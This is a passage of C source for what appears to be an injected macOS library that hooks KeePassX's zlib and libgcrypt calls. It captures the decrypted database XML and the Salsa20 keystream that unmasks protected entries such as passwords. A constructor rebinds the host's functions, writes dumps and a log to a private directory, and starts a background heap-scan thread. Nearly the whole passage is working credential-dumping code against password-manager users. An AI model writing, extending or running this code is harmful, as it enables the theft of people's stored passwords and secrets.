/* Interposed functions                                                   */
/* --------------------------------------------------------------------- */

/*
 * Resolves the original function through dlsym(RTLD_NEXT) (libz/libgcrypt
 * sit behind this image in the process search order), with a fallback
 * that locates a loaded image by basename and dlopens its realpath.
 */
static void *resolve_next(const char *symbol, const char *image_prefix)
{
    void *address = dlsym(RTLD_NEXT, symbol);
    uint32_t i;

    if (address != NULL)
        return address;
    for (i = 0; i < _dyld_image_count(); i++) {
        const char *name = _dyld_get_image_name(i);
        const char *base;

        if (name == NULL)
            continue;
        base = strrchr(name, '/');
        base = base != NULL ? base + 1 : name;
        if (strncmp(base, image_prefix, strlen(image_prefix)) == 0) {
            void *handle = dlopen(name, RTLD_NOW);

            if (handle != NULL) {
                address = dlsym(handle, symbol);
                if (address != NULL)
                    return address;
            }
        }
    }
    return NULL;
}

/* Retryable: gcrypt may only become reachable after the host dlopens
 * it, so each hook re-attempts until the pointers are non-NULL. */
static void ensure_resolved(void)
{
    if (real_inflate == NULL)
        real_inflate =
            (int (*)(z_streamp, int))resolve_next("inflate", "libz");
    if (real_gcry_cipher_open == NULL)
        real_gcry_cipher_open = (unsigned int (*)(void **, int, int,
                                                  unsigned int))
            resolve_next("gcry_cipher_open", "libgcrypt");
    if (real_gcry_cipher_close == NULL)
        real_gcry_cipher_close =
            (void (*)(void *))dlsym(RTLD_NEXT, "gcry_cipher_close");
    if (real_gcry_cipher_decrypt == NULL)
        real_gcry_cipher_decrypt =
            (unsigned int (*)(void *, void *, size_t, const void *,
                              size_t))
                resolve_next("gcry_cipher_decrypt", "libgcrypt");
    if (real_gcry_cipher_encrypt == NULL)
        real_gcry_cipher_encrypt =
            (unsigned int (*)(void *, void *, size_t, const void *,
                              size_t))
                resolve_next("gcry_cipher_encrypt", "libgcrypt");
    if (real_gcry_map_name == NULL)
        real_gcry_map_name =
            (int (*)(const char *))resolve_next("gcry_cipher_map_name",
                                                "libgcrypt");

    if (real_inflate == NULL) {
        if (g_resolved != 1)
            kd_log("zlib inflate unresolvable (yet); XML capture waits");
        g_resolved = 1;
        return;
    }
    if (real_gcry_cipher_open == NULL ||
        real_gcry_cipher_decrypt == NULL) {
        if (g_resolved != 1)
            kd_log("libgcrypt unresolvable (yet); protected-value "
                   "capture waits");
        g_resolved = 1;
        return;
    }
    g_resolved = 2;
}

int inflate(z_streamp strm, int flush)
{
    Bytef *out = strm->next_out;
    uInt avail_out_before = strm->avail_out;
    int rc;

    ensure_resolved();
    if (real_inflate == NULL) {
        /* KeePassX requires working inflate for every database read;
         * resolving it has always worked (libz is a direct dependency),
         * so give up loudly rather than corrupt the host. */
        write(STDERR_FILENO, LOG_TAG "inflate unresolvable\n",
              sizeof(LOG_TAG "inflate unresolvable\n") - 1);
        _exit(70);
    }
    rc = real_inflate(strm, flush);
    if (avail_out_before > strm->avail_out) {
        size_t produced = (size_t)(avail_out_before - strm->avail_out);

        append_capture(out, produced);
    }
    return rc;
}

unsigned int gcry_cipher_open(void **handle, int algo, int mode,
                              unsigned int flags)
{
    unsigned int rc;

    ensure_resolved();
    if (real_gcry_cipher_open == NULL) {
        /* Largely unreachable: the host only calls this when its own
         * libgcrypt dependency is loaded, which is exactly what the lazy
         * resolver needs. Fail closed rather than crash. */
        kd_log("gcry_cipher_open unresolvable");
        _exit(71);
    }
    rc = real_gcry_cipher_open(handle, algo, mode, flags);
    if (rc == 0 && handle != NULL) {
        pthread_mutex_lock(&g_lock);
        if (g_salsa_algo == 0)
            resolve_salsa_algo();
        if (g_salsa_algo > 0 && algo == g_salsa_algo)
            salsa_track(*handle);
        pthread_mutex_unlock(&g_lock);
    }
    return rc;
}

void gcry_cipher_close(void *handle)
{
    ensure_resolved();
    pthread_mutex_lock(&g_lock);
    salsa_untrack(handle);
    pthread_mutex_unlock(&g_lock);
    if (real_gcry_cipher_close != NULL)
        real_gcry_cipher_close(handle);
}

/*
 * KeePass2RandomStream pulls its Salsa20 keystream by encrypting a zero
 * buffer in place (gcry_cipher_encrypt(hd, buf, n, NULL, 0)); those are
 * the only salsa outputs the reader produces. in != NULL calls belong to
 * the write path and are ignored.
 */
unsigned int gcry_cipher_encrypt(void *handle, void *out, size_t outsize,
                                 const void *in, size_t inlen)
{
    unsigned int rc;

    ensure_resolved();
    if (real_gcry_cipher_encrypt == NULL) {
        /* Unreachable in practice: this hook only runs because the host
         * already resolved libgcrypt; failing loudly beats decrypting
         * or saving silently wrong data. */
        kd_log("gcry_cipher_encrypt unresolvable");
        _exit(73);
    }
    rc = real_gcry_cipher_encrypt(handle, out, outsize, in, inlen);
    /*
     * KeePass2RandomStream::loadBlock() zero-fills its buffer and pulls
     * keystream via processInPlace (in == NULL, in-place XOR onto the
     * buffer). This bundled gcrypt reports Salsa20 blklen 1, so loadBlock
     * arrives as single-byte calls; gcrypt advances its stream by outsize
     * bytes either way, so the captured outputs concatenated in call
     * order are the keystream. in != NULL calls belong to the write path
     * and are ignored.
     */
    if (rc == 0 && out != NULL && in == NULL) {
        pthread_mutex_lock(&g_lock);
        if (salsa_tracked(handle))
            ks_capture((const uint8_t *)out, outsize);
        pthread_mutex_unlock(&g_lock);
    }
    return rc;
}

unsigned int gcry_cipher_decrypt(void *handle, void *out, size_t outsize,
                                 const void *in, size_t inlen)
{
    unsigned int rc;

    ensure_resolved();
    if (real_gcry_cipher_decrypt == NULL) {
        kd_log("gcry_cipher_decrypt unresolvable");
        _exit(72);
    }
    rc = real_gcry_cipher_decrypt(handle, out, outsize, in, inlen);
    if (rc == 0 && out != NULL) {
        size_t produced = in != NULL ? inlen : outsize;

        pthread_mutex_lock(&g_lock);
        if (salsa_tracked(handle))
            queue_push((const uint8_t *)out, produced);
        pthread_mutex_unlock(&g_lock);
    }
    return rc;
}

/* --------------------------------------------------------------------- */
/* Initialization                                                         */
/* --------------------------------------------------------------------- */

__attribute__((constructor))
static void keepassx_dump_init(void)
{
    static const struct rebind_target targets[] = {
        { "inflate", (void *)inflate },
        { "gcry_cipher_open", (void *)gcry_cipher_open },
        { "gcry_cipher_close", (void *)gcry_cipher_close },
        { "gcry_cipher_decrypt", (void *)gcry_cipher_decrypt },
        { "gcry_cipher_encrypt", (void *)gcry_cipher_encrypt },
    };
    const char *dir = getenv("KEEPASSX_DUMP_DIR");
    char path[1200];
    struct stat st;
    pthread_t worker;

    if (dir == NULL || *dir == '\0')
        dir = DEFAULT_DUMP_DIR;
    snprintf(g_dump_dir, sizeof(g_dump_dir), "%s", dir);
    mkdir(g_dump_dir, 0700);

    dump_path(path, sizeof(path), "dump.log");
    g_log_fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0600);

    if (stat(g_dump_dir, &st) != 0 || !S_ISDIR(st.st_mode))
        kd_log("dump directory %s unusable; output will fail",
               g_dump_dir);

    g_settle_ms = env_long("KEEPASSX_DUMP_SETTLE_MS", DEFAULT_SETTLE_MS, 0);
    if (g_settle_ms == 0)
        g_settle_ms = DEFAULT_SETTLE_MS;
    g_scan_interval_secs = env_long("KEEPASSX_DUMP_SCAN_INTERVAL",
                                    DEFAULT_SCAN_INTERVAL_SECS, 0);
    {
        long max_mb = env_long("KEEPASSX_DUMP_MAX_XML_MB",
                               DEFAULT_MAX_XML_MB, 1);

        if (max_mb <= 4096)
            g_max_xml_bytes = (size_t)max_mb << 20;
    }

    kd_log("loaded into pid %d; dump dir %s", getpid(), g_dump_dir);
    ensure_resolved();
    resolve_salsa_algo();

    rebind_main_executable(targets, sizeof(targets) / sizeof(targets[0]));

    if (pthread_create(&worker, NULL, worker_main, NULL) != 0) {
        kd_log("worker thread creation failed; settle/heap scan inactive");
    } else {
        pthread_detach(worker);
    }
}
